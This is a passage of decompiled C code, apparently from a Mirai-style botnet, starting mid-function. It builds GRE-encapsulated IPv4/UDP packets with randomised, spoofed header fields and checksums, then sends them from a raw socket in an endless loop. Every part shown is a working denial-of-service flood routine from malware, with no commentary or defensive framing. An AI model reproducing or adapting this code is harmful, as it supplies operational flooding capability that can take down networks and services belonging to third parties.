        uVar18 = uVar13 & 0xffff;
        uVar22 = (uVar18 + 0x42 & 0xff) << 8 | uVar18 + 0x42 >> 8 & 0xff;
        uVar23 = (uVar18 + 0x1c & 0xff) << 8 | uVar18 + 0x1c >> 8 & 0xff;
        uVar1 = (ushort)((uVar18 + 8 & 0xff) << 8) | (ushort)(uVar18 + 8 >> 8) & 0xff;
        uVar11 = (uVar11 & 0xff) << 8 | uVar20 >> 8;
        uVar18 = (~uVar19 & 0xff) << 8 | ~uVar19 >> 8 & 0xff;
        uVar10 = (uVar10 & 0xff) << 8 | uVar19 >> 8;
        uVar25 = uVar22 | uVar10 << 0x10;
        uVar24 = uVar23 | uVar18 << 0x10;
        uVar12 = (uVar12 & 0xff) << 8 | uVar21 >> 8;
        uVar26 = uVar11 | uVar12 << 0x10;
        if (cVar4 == '\0') {
          if (cVar6 == '\0') {
            do {
              iVar15 = local_3c;
              puVar16 = (undefined1 *)calloc(0x5e6,4);
              *puVar16 = 0x45;
              *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
              *(int *)(puVar16 + 0xc) = iVar14;
              *(uint *)(puVar16 + 0x28) = uVar24;
              puVar16[1] = uVar2;
              *(uint *)(puVar16 + 2) = uVar25;
              puVar16[8] = uVar3;
              *(undefined4 *)(puVar16 + 0x10) = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
              puVar16[0x26] = 0x45;
              puVar16[9] = 0x2f;
              puVar16[0x27] = uVar2;
              *(undefined2 *)(puVar16 + 0x16) = 0x5865;
              puVar16[0x2e] = uVar3;
              *(undefined2 *)(puVar16 + 0x24) = 8;
              puVar16[0x2f] = 0x11;
              iVar15 = rand_next();
              *(ushort *)(puVar16 + 0x3e) = uVar1;
              *(int *)(puVar16 + 0x36) = 0x3ff - iVar15;
              *(uint *)(puVar16 + 0x3a) = uVar26;
              local_3c = local_3c + 1;
              *(int *)(puVar16 + 0x32) = iVar15;
            } while (local_3c < (int)param_1);
          }
          else {
            do {
              iVar15 = local_3c;
              puVar16 = (undefined1 *)calloc(0x5e6,4);
              *puVar16 = 0x45;
              *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
              *(int *)(puVar16 + 0xc) = iVar14;
              *(uint *)(puVar16 + 0x28) = uVar24;
              puVar16[1] = uVar2;
              *(uint *)(puVar16 + 2) = uVar25;
              puVar16[8] = uVar3;
              *(undefined4 *)(puVar16 + 0x10) = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
              puVar16[0x26] = 0x45;
              puVar16[9] = 0x2f;
              puVar16[0x27] = uVar2;
              *(undefined2 *)(puVar16 + 0x16) = 0x5865;
              puVar16[0x2e] = uVar3;
              *(undefined2 *)(puVar16 + 0x24) = 8;
              puVar16[0x2f] = 0x11;
              uVar17 = rand_next();
              *(ushort *)(puVar16 + 0x3e) = uVar1;
              local_3c = local_3c + 1;
              *(undefined4 *)(puVar16 + 0x32) = uVar17;
              *(uint *)(puVar16 + 0x3a) = uVar26;
              *(undefined4 *)(puVar16 + 0x36) = *(undefined4 *)(puVar16 + 0x10);
            } while (local_3c < (int)param_1);
          }
        }
        else if (cVar6 == '\0') {
          do {
            iVar15 = local_3c;
            puVar16 = (undefined1 *)calloc(0x5e6,4);
            *(int *)(puVar16 + 0xc) = iVar14;
            puVar16[1] = uVar2;
            *(uint *)(puVar16 + 2) = uVar25;
            uVar17 = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
            *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
            *(undefined4 *)(puVar16 + 0x10) = uVar17;
            *puVar16 = 0x45;
            puVar16[0x26] = 0x45;
            *(undefined2 *)(puVar16 + 6) = 0x40;
            *(undefined2 *)(puVar16 + 0x2c) = 0x40;
            puVar16[8] = uVar3;
            puVar16[9] = 0x2f;
            puVar16[0x27] = uVar2;
            *(undefined2 *)(puVar16 + 0x16) = 0x5865;
            *(uint *)(puVar16 + 0x28) = uVar24;
            *(undefined2 *)(puVar16 + 0x24) = 8;
            puVar16[0x2e] = uVar3;
            puVar16[0x2f] = 0x11;
            iVar15 = rand_next();
            *(int *)(puVar16 + 0x36) = 0x3ff - iVar15;
            *(ushort *)(puVar16 + 0x3e) = uVar1;
            local_3c = local_3c + 1;
            *(uint *)(puVar16 + 0x3a) = uVar26;
            *(int *)(puVar16 + 0x32) = iVar15;
          } while (local_3c < (int)param_1);
        }
        else {
          do {
            iVar15 = local_3c;
            puVar16 = (undefined1 *)calloc(0x5e6,4);
            *puVar16 = 0x45;
            *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
            *(short *)(puVar16 + 2) = (short)uVar22;
            *(short *)(puVar16 + 4) = (short)uVar10;
            uVar17 = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
            *(int *)(puVar16 + 0xc) = iVar14;
            *(short *)(puVar16 + 0x28) = (short)uVar23;
            *(undefined4 *)(puVar16 + 0x10) = uVar17;
            puVar16[1] = uVar2;
            *(undefined2 *)(puVar16 + 6) = 0x40;
            *(undefined2 *)(puVar16 + 0x2c) = 0x40;
            puVar16[8] = uVar3;
            puVar16[9] = 0x2f;
            puVar16[0x26] = 0x45;
            *(undefined2 *)(puVar16 + 0x16) = 0x5865;
            puVar16[0x27] = uVar2;
            *(undefined2 *)(puVar16 + 0x24) = 8;
            *(short *)(puVar16 + 0x2a) = (short)uVar18;
            puVar16[0x2f] = 0x11;
            puVar16[0x2e] = uVar3;
            uVar17 = rand_next();
            *(short *)(puVar16 + 0x3a) = (short)uVar11;
            local_3c = local_3c + 1;
            *(ushort *)(puVar16 + 0x3e) = uVar1;
            *(undefined4 *)(puVar16 + 0x32) = uVar17;
            *(short *)(puVar16 + 0x3c) = (short)uVar12;
            *(undefined4 *)(puVar16 + 0x36) = *(undefined4 *)(puVar16 + 0x10);
          } while (local_3c < (int)param_1);
        }
      }
      do {
        do {
          local_3c = 0;
        } while (param_1 == 0);
        do {
          iVar15 = local_3c * 0x18 + param_2;
          __buf = *(void **)((int)pvVar9 + local_3c * 4);
          if (*(byte *)(iVar15 + 0x14) < 0x20) {
            uVar11 = *(uint *)(iVar15 + 0x10);
            uVar10 = rand_next();
            uVar10 = (uVar11 << 0x18 | (uVar11 >> 8 & 0xff) << 0x10 | (uVar11 >> 0x10 & 0xff) << 8 |
                     uVar11 >> 0x18) + (uVar10 >> (uint)*(byte *)(local_3c * 0x18 + param_2 + 0x14))
            ;
            *(uint *)((int)__buf + 0x10) =
                 uVar10 * 0x1000000 | (uVar10 >> 8 & 0xff) << 0x10 | (uVar10 >> 0x10 & 0xff) << 8 |
                 uVar10 >> 0x18;
            if (iVar14 == -1) goto LAB_000177d0;
LAB_00017660:
            if (uVar19 != 0xffff) goto LAB_0001766c;
LAB_000177e4:
            sVar8 = rand_next();
            *(short *)((int)__buf + 4) = sVar8;
            *(short *)((int)__buf + 0x2a) = 999 - sVar8;
            if (uVar20 == 0xffff) goto LAB_00017808;
LAB_00017678:
            if (uVar21 != 0xffff) goto LAB_00017684;
LAB_0001781c:
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x3c) = uVar7;
            if (cVar6 == '\0') goto LAB_00017834;
            uVar17 = *(undefined4 *)((int)__buf + 0x10);
          }
          else {
            if (iVar14 != -1) goto LAB_00017660;
LAB_000177d0:
            uVar17 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar17;
            if (uVar19 == 0xffff) goto LAB_000177e4;
LAB_0001766c:
            if (uVar20 != 0xffff) goto LAB_00017678;
LAB_00017808:
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x3a) = uVar7;
            if (uVar21 == 0xffff) goto LAB_0001781c;
LAB_00017684:
            if (cVar6 == '\0') {
LAB_00017834:
              uVar17 = rand_next();
            }
            else {
              uVar17 = *(undefined4 *)((int)__buf + 0x10);
            }
          }
          *(undefined4 *)((int)__buf + 0x36) = uVar17;
          local_38 = rand_next();
          local_34 = rand_next();
          local_30 = rand_next();
          util_memcpy((int)__buf + 0x18,&local_38,4);
          util_memcpy((int)__buf + 0x1e,&local_34,4);
          util_memcpy((int)__buf + 0x1c,&local_30,2);
          util_memcpy((int)__buf + 0x22,(int)&local_30 + 2,2);
          if (cVar5 != '\0') {
            rand_str((int)__buf + 0x42,uVar13);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar7 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar7;
          *(undefined2 *)((int)__buf + 0x30) = 0;
          uVar7 = checksum_generic((int)__buf + 0x26,0x14);
          *(undefined2 *)((int)__buf + 0x30) = uVar7;
          *(undefined2 *)((int)__buf + 0x40) = 0;
          uVar7 = checksum_tcpudp((int)__buf + 0x26,(int)__buf + 0x3a,
                                  *(undefined2 *)((int)__buf + 0x3e),uVar13 + 8);
          *(undefined2 *)((int)__buf + 0x40) = uVar7;
          __addr = (sockaddr *)(param_2 + local_3c * 0x18);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)__buf + 0x10);
          *(undefined4 *)(param_2 + local_3c * 0x18) = 2;
          sendto(__fd,__buf,uVar13 + 0x42,0x4000,__addr,0x10);
          local_3c = local_3c + 1;
        } while (local_3c < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  if (local_2c == *DAT_00017ae0) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}

